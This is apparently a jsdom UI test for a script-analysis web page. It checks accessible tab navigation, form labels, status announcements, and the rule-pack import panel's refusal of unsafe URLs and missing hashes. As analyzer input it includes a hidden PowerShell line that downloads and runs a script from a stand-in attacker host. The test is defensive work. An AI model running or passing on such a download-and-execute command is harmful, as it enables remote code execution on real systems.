/* UI test (jsdom) for keyboard and screen-reader behaviour, and the rule-pack import panel's refusal paths.
   Real-browser checks (axe-core, phone size, a download from a pinned host) were run separately; this keeps the markup from regressing.
   Run from the site folder:  JSDOM_DIR=<folder with node_modules/jsdom> node tests/analyze_ui3.test.js */
const path = require("path"), fs = require("fs"), R = path.join(__dirname, "..");
let JSDOM; try { JSDOM = require("jsdom").JSDOM; } catch (e) { JSDOM = require(path.join(process.env.JSDOM_DIR || "", "node_modules", "jsdom")).JSDOM; }
let fails = 0, n = 0; function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 300))); } }
const sleep = ms => new Promise(r => setTimeout(r, ms)), errors = [];
(async () => {
  const dom = await JSDOM.fromFile(path.join(R, "analyze.html"), { runScripts: "dangerously", resources: "usable", pretendToBeVisual: true, beforeParse(w) {
    w.TextEncoder = TextEncoder; w.TextDecoder = TextDecoder; Object.defineProperty(w, "crypto", { value: require("crypto").webcrypto, configurable: true });
    w.HTMLElement.prototype.scrollIntoView = function () { }; w.IntersectionObserver = w.ResizeObserver = class { observe() { } unobserve() { } disconnect() { } };
    w.matchMedia = () => ({ matches: false, addListener() { }, addEventListener() { }, removeEventListener() { } });
    w.fetch = function (u) { u = String(u).split("?")[0]; const f = path.join(R, u.replace(/^.*\/\/[^/]+\//, "")); if (fs.existsSync(f) && fs.statSync(f).isFile()) { const t = fs.readFileSync(f, "utf8"); return Promise.resolve({ ok: true, status: 200, headers: { get: () => null }, text: () => Promise.resolve(t), json: () => Promise.resolve(JSON.parse(t)) }); } return Promise.resolve({ ok: false, status: 404, json: () => Promise.reject(new Error("404")) }); };
    w.addEventListener("error", e => errors.push(String(e.message)));
  } });
  const w = dom.window, d = w.document; await sleep(900);
  const key = (el, k) => el.dispatchEvent(new w.KeyboardEvent("keydown", { key: k, bubbles: true, cancelable: true }));
  const tabs = ["file", "script", "cmp"].map(k => d.getElementById("tb-" + k));

  /* tabs */
  ok("tabs wired to their panels", tabs.every((t, i) => t.getAttribute("aria-controls") === "pn-" + ["file", "script", "cmp"][i] && d.getElementById(t.getAttribute("aria-controls")).getAttribute("role") === "tabpanel" && d.getElementById(t.getAttribute("aria-controls")).getAttribute("aria-labelledby") === t.id));
  ok("only the selected tab is in the tab order", tabs.map(t => t.tabIndex).join() === "0,-1,-1", tabs.map(t => t.tabIndex));
  tabs[0].focus(); key(tabs[0], "ArrowRight");
  ok("arrow right selects and focuses the next tab", tabs[1].getAttribute("aria-selected") === "true" && d.activeElement === tabs[1] && d.getElementById("pn-script").hidden === false && d.getElementById("pn-file").hidden === true);
  ok("roving tab order follows", tabs.map(t => t.tabIndex).join() === "-1,0,-1");
  key(tabs[1], "ArrowRight"); ok("arrow right reaches the compare tab", tabs[2].getAttribute("aria-selected") === "true");
  key(tabs[2], "ArrowRight"); ok("arrow right wraps to the first tab", tabs[0].getAttribute("aria-selected") === "true");
  key(tabs[0], "ArrowLeft"); ok("arrow left wraps to the last tab", tabs[2].getAttribute("aria-selected") === "true");
  key(tabs[2], "Home"); ok("home selects the first tab", tabs[0].getAttribute("aria-selected") === "true");
  key(tabs[0], "End"); ok("end selects the last tab", tabs[2].getAttribute("aria-selected") === "true");
  key(tabs[2], "x"); ok("other keys do nothing", tabs[2].getAttribute("aria-selected") === "true");
  tabs[1].click(); ok("clicking still works", tabs[1].getAttribute("aria-selected") === "true" && tabs[1].tabIndex === 0);

  /* names and labels */
  const drop = d.getElementById("an-drop");
  ok("drop zone is a keyboard button named by its visible text", drop.getAttribute("role") === "button" && drop.tabIndex === 0 && !drop.hasAttribute("aria-label") && /Drop a file here/.test(drop.textContent));
  const unlabeled = Array.from(d.querySelectorAll("input:not([type=hidden]):not([hidden]),select,textarea")).filter(e => !(e.getAttribute("aria-label") || e.getAttribute("aria-labelledby") || (e.labels && e.labels.length) || e.closest("label"))).map(e => e.id || e.tagName);
  ok("every form control has a name", unlabeled.length === 0, unlabeled);
  ok("buttons all have text or a name", Array.from(d.querySelectorAll("button")).every(b => (b.textContent.trim() || b.getAttribute("aria-label"))));
  ok("decorative svgs are hidden from screen readers", Array.from(d.querySelectorAll("svg")).every(s => s.getAttribute("aria-hidden") === "true" || s.getAttribute("role") || s.querySelector("title")));
  ok("page has one h1 and a main landmark", d.querySelectorAll("h1").length === 1 && d.querySelectorAll("main").length === 1);
  const ids = Array.from(d.querySelectorAll("[id]")).map(e => e.id), dup = ids.filter((x, i) => ids.indexOf(x) !== i);
  ok("no duplicate ids", dup.length === 0, dup);

  /* results are announced as one sentence, not by re-reading the whole report */
  ok("report area is not a live region", !d.getElementById("an-out").hasAttribute("aria-live"));
  const sr = d.getElementById("an-sr"); ok("status region exists and is polite", sr && sr.getAttribute("role") === "status" && sr.getAttribute("aria-live") === "polite" && sr.classList.contains("sr-only"));
  tabs[1].click(); d.getElementById("an-code").value = "powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://evil.test/p.ps1')";
  d.getElementById("an-run").click(); await sleep(1800);
  ok("analysis announces a short summary", /^Analysis finished\. .+, score \d+ out of 100, \d+ findings?\.$/.test(sr.textContent), sr.textContent);

  /* rule-pack import: refusals that need no network */
  const info = () => d.getElementById("an-pk-info").textContent, url = d.getElementById("an-pk-url"), hash = d.getElementById("an-pk-hash"), go = d.getElementById("an-pk-imp");
  ok("import inputs are labelled and the panel has a status region", url.getAttribute("aria-label") && hash.getAttribute("aria-label") && d.getElementById("an-pk-info").getAttribute("role") === "status");
  url.value = "http://example.org/p.yar"; hash.value = "0".repeat(64); go.click(); ok("http refused", /Only https/.test(info()), info());
  url.value = "javascript:alert(1)"; go.click(); ok("javascript: refused", /Only https/.test(info()), info());
  url.value = "https://user:pw@example.org/p.yar"; go.click(); ok("login in address refused", /user name or password/.test(info()), info());
  url.value = "https://example.org/p.yar"; hash.value = ""; go.click(); ok("missing hash refused before any download", /Paste the SHA-256/.test(info()), info());
  hash.value = "not-a-hash"; go.click(); ok("malformed hash refused before any download", /Paste the SHA-256/.test(info()), info());
  ok("nothing was loaded by any refused attempt", d.getElementById("an-pk").value === "");
  ok("page errors", errors.length === 0, errors);
  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); process.exit(fails ? 1 : 0);
})();
